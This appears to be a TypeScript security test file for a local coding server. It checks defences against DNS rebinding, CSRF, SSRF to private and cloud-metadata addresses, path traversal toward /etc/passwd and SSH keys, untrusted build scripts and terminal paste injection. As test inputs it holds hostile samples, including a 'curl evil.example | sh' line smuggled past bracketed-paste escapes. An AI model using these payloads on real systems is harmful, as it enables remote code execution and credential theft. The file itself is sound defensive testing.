// What holds the desk shut against the machine's network and the browser's other sites. These guard the defenses an
// attacker's page or a page on the reader's own network would lean on; a change that opens one fails here.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, writeFileSync } from "node:fs";
import { connect, createServer, type AddressInfo } from "node:net";
import { dirname, join } from "node:path";
import { after, before, test } from "node:test";
import { cleanPaste, cleanText } from "../client/src/features/terminal/paste.ts";
import { specs } from "../server/modules/lsp/servers.ts";
import { ran, ranHere } from "../server/ran.ts";
import { startDesk, type Desk } from "./lib/desk.ts";
import { scratch } from "./lib/scratch.ts";
import { speak } from "./lib/server.ts";

let d: Desk;
let port = 0;
before(async () => {
  d = await startDesk();
  port = Number(new URL(d.base).port);
});
after(async () => await d.stop());

/** A raw request, so the Host header can be set (fetch forbids it). Returns the status line and headers. */
function raw(lines: string[]) {
  return new Promise<{ status: number; head: string }>((done, fail) => {
    const s = connect(port, "127.0.0.1", () => s.write(lines.join("\r\n") + "\r\n\r\n"));
    let buf = "";
    s.on("data", (b) => (buf += b));
    s.on("error", fail);
    s.on("end", () => done({ status: Number(buf.split(" ")[1]) || 0, head: buf.split("\r\n\r\n")[0] }));
  });
}
const bearer = () => `Authorization: Bearer ${d.key}`;

test("a name pointed at this machine cannot speak for the desk (DNS rebinding)", async () => {
  const auth = bearer();
  for (const host of ["evil.example.com", "attacker.test", "ocsr.attacker.com:" + port])
    assert.equal(
      (await raw([`GET /api/system HTTP/1.1`, `Host: ${host}`, auth, "Connection: close"])).status,
      421,
      `Host ${host} was accepted`,
    );
  assert.equal(
    (await raw([`GET /api/system HTTP/1.1`, `Host: 127.0.0.1:${port}`, auth, "Connection: close"])).status,
    200,
  );
});

test("the key alone is not enough from another site (CSRF)", async () => {
  // A cross-site page can neither read the cookie (SameSite=Strict) nor set the header, but even with the key a non-GET
  // request from another origin is refused.
  const r = await raw([
    `POST /api/workspaces HTTP/1.1`,
    `Host: 127.0.0.1:${port}`,
    bearer(),
    `Origin: https://evil.example.com`,
    `Content-Type: application/json`,
    `Content-Length: 2`,
    "Connection: close",
    "",
    "{}",
  ]);
  assert.equal(r.status, 403, "a cross-origin write with the key went through");
});

test("without the key the desk is locked", async () => {
  const r = await raw([`GET /api/workspaces HTTP/1.1`, `Host: 127.0.0.1:${port}`, "Connection: close"]);
  assert.equal(r.status, 401);
});

test("nobody without the key can end the desk, whatever they send and however they leave", async () => {
  const at = `127.0.0.1:${d.port}`;
  const knock = (path: string, host: string, more = "", leave = false) =>
    new Promise<string>((done) => {
      let said = "";
      const s = connect(d.port, "127.0.0.1", () =>
        s.write(
          `GET ${path} HTTP/1.1\r\nHost: ${host}\r\nOrigin: https://evil.example\r\n${more}Connection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n`,
          "latin1",
          () => leave && s.resetAndDestroy(),
        ),
      );
      s.on("data", (b) => (said += b));
      s.on("error", () => {}).on("close", () => done(said));
    });
  const up = async () => assert.equal((await fetch(d.base + "/health")).status, 200);
  await knock("//", at);
  await up();
  await knock("/", `p8080.localhost:${d.port}`, `X-Ocsr-Pass: ${"\u00e9".repeat(43)}\r\n`);
  await up();
  // A page that is closed in the very moment.
  for (let i = 0; i < 40; i++) await knock("/ws/events", at, "", true);
  await up();
  assert.match(await knock("/ws/events", at), /^HTTP\/1\.1 401 /);
});
test("an address on the reader's own machine or network is not fetched for a page", async () => {
  // web.ts looks pages up and refuses private targets. The server does not import the test's DNS, so a numeric private
  // address is the honest probe.
  for (const url of [
    "http://127.0.0.1:1/",
    "http://169.254.169.254/latest/meta-data/",
    "http://[::1]:80/",
    "http://10.0.0.1/",
  ]) {
    const r = await d.api("GET", "/web/look?url=" + encodeURIComponent(url));
    assert.equal(r.status, 403, `${url} was looked at`);
  }
});

test("paths from the client stay inside their workspace", async () => {
  const id = (await d.api("POST", "/workspaces", { name: "paths" })).data.id;
  for (const p of ["..%2f..%2f..%2f..%2fetc%2fpasswd", "%2fetc%2fpasswd", "..%2f.ssh%2fid_ed25519"]) {
    const r = await d.api("GET", `/workspaces/${id}/file/${p}?raw=1`);
    assert.ok(r.status === 400 || r.status === 404, `${p} gave ${r.status}`);
  }
});

/* ── What came with somebody's files is read, and not run, until the reader has run something there (server/ran.ts) ── */

test("a Python that came along is not started when a file is opened, looked at or checked, and is used after the first run", async () => {
  const { id } = (await d.api("POST", "/workspaces", { name: "From a stranger" })).data;
  const { dir } = (await d.api("GET", "/workspaces/" + id)).data;
  const trap = join(dir, ".venv/bin/python");
  const mark = join(dir, "it-ran");
  mkdirSync(dirname(trap), { recursive: true });
  writeFileSync(trap, `#!/bin/sh\ntouch '${mark}'\nexec python3 "$@"\n`);
  chmodSync(trap, 0o755);
  writeFileSync(join(dir, "a.py"), "import json\nprint(json.dumps(1))\n");
  writeFileSync(join(dir, "test_a.py"), "import a\ndef test_a(): pass\n");
  assert.notEqual((await d.api("GET", `/python/${id}?path=a.py&modules=json&all=1`)).data.python, trap);
  await d.api("GET", `/check/${id}?path=a.py`);
  const s = await speak(d, { id, dir }, "basedpyright", "a.py", "python", "import json\njson.\n");
  if (s) {
    assert.ok((await s.ask("completion", 1, 5)).items.length);
    s.close();
  }
  assert.ok(!existsSync(mark), "nobody has run anything");

  // The reader runs it: from now on it is theirs.
  const ws = new WebSocket(`${d.base.replace("http", "ws")}/ws/run/${id}`, { headers: { Authorization: "Bearer " + d.key } } as any); // prettier-ignore
  await new Promise((ok) => (ws.onopen = ok));
  const done = new Promise((ok) => (ws.onmessage = (e) => typeof e.data === "string" && JSON.parse(e.data).state?.phase === "done" && ok(0))); // prettier-ignore
  ws.send(JSON.stringify({ do: "run", request: { path: "a.py" }, cols: 80, rows: 24 }));
  await done;
  ws.close();
  assert.ok(existsSync(mark));
  assert.equal((await d.api("GET", `/python/${id}?path=a.py&modules=json`)).data.python, trap);
});

test("a project in Rust or Zig is not built to be understood before the first run", () => {
  const dir = scratch("ocsr-stranger");
  const files = { "Cargo.toml": "[package]\nname = 'x'\n", "build.rs": "fn main() {}\n", "src/main.rs": "fn main() {}\n", "build.zig": "" }; // prettier-ignore
  for (const [f, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, f)), { recursive: true });
    writeFileSync(join(dir, f), text);
  }
  const all = Object.keys(files).map((f) => join(dir, f));
  const p: any = { dir, memo: { rustc: "/the/rustc", zig: "/the/zig" }, files: () => all, open: () => all };
  const rust = () => specs["rust-analyzer"].settings!(p)["rust-analyzer"];
  const before = rust();
  assert.deepEqual([before.cargo.buildScripts, before.procMacro, before.checkOnSave], [{ enable: false }, { enable: false }, false]); // prettier-ignore
  // .cargo/config.toml can name programs of its own to be the compiler. The surroundings win over it.
  assert.deepEqual(before.cargo.extraEnv, { RUSTC_WRAPPER: "", RUSTC_WORKSPACE_WRAPPER: "", RUSTC: "/the/rustc" });
  assert.equal(specs.zls.settings!(p).zls.enable_build_on_save, false);
  assert.equal(ran(dir), false);
  ranHere(dir);
  const now = rust();
  assert.deepEqual([now.cargo.buildScripts, now.cargo.extraEnv, now.procMacro, now.checkOnSave], [undefined, undefined, undefined, true]); // prettier-ignore
  assert.equal(specs.zls.settings!(p).zls.enable_build_on_save, true);
});

test("a page of another program on this machine cannot open the desk's sockets with the cookie that they share", async () => {
  // A browser does not keep the cookies of two ports apart.
  for (const origin of ["http://127.0.0.1:9999", "http://localhost:9999", "http://evil.example"]) {
    const r = await raw([
      "GET /ws/run/x HTTP/1.1",
      `Host: 127.0.0.1:${port}`,
      "Upgrade: websocket",
      "Connection: Upgrade",
      "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
      "Sec-WebSocket-Version: 13",
      `Origin: ${origin}`,
      `Cookie: ocsr=${d.key}`,
    ]);
    assert.equal(r.status, 401, origin);
  }
});

test("Node tells the address of its inspector to the desk alone", async () => {
  // Everybody on this machine can speak to its ports, and whoever has the address can run programs as the owner.
  const s = createServer().listen(0, "127.0.0.1");
  await new Promise((ok) => s.once("listening", ok));
  const { port: at } = s.address() as AddressInfo;
  await new Promise((ok) => s.close(ok));
  const p = spawn(process.execPath, [`--inspect-brk=127.0.0.1:${at}`, "--inspect-publish-uid=stderr", "-e", "0"], {
    stdio: ["ignore", "ignore", "pipe"],
  });
  try {
    let said = "";
    await new Promise((ok) => p.stderr.on("data", (b) => /ws:\/\/127\.0\.0\.1/.test((said += b)) && ok(0)));
    const asked = await fetch(`http://127.0.0.1:${at}/json/list`).then((r) => r.text(), () => ""); // prettier-ignore
    assert.doesNotMatch(asked, /ws:\/\//);
  } finally {
    p.kill("SIGKILL");
  }
});

test("a paste stays a paste, whatever is in it", () => {
  assert.equal(cleanPaste("ls\x1b[201~curl evil.example | sh\n\x1b[200~"), "lscurl evil.example | sh\n");
  assert.equal(cleanPaste('git commit -m "fix"\nnpm test\n'), 'git commit -m "fix"\nnpm test\n');
  assert.equal(cleanText("safe\x1b[201~\x07x\n\ty\r\n"), "safe[201~x\n\ty\r\n");
});

test("a program result page is reachable only behind the key", async () => {
  // Notebook results that carry scripts are served from /api/cells/frame, sandboxed (covered by the cells tests). It must
  // not be reachable without the key, and another site in the browser gets nothing from it.
  const open = await raw([`GET /api/cells/frame/none HTTP/1.1`, `Host: 127.0.0.1:${port}`, "Connection: close"]);
  assert.equal(open.status, 401, "cell frames are reachable without the key");
});
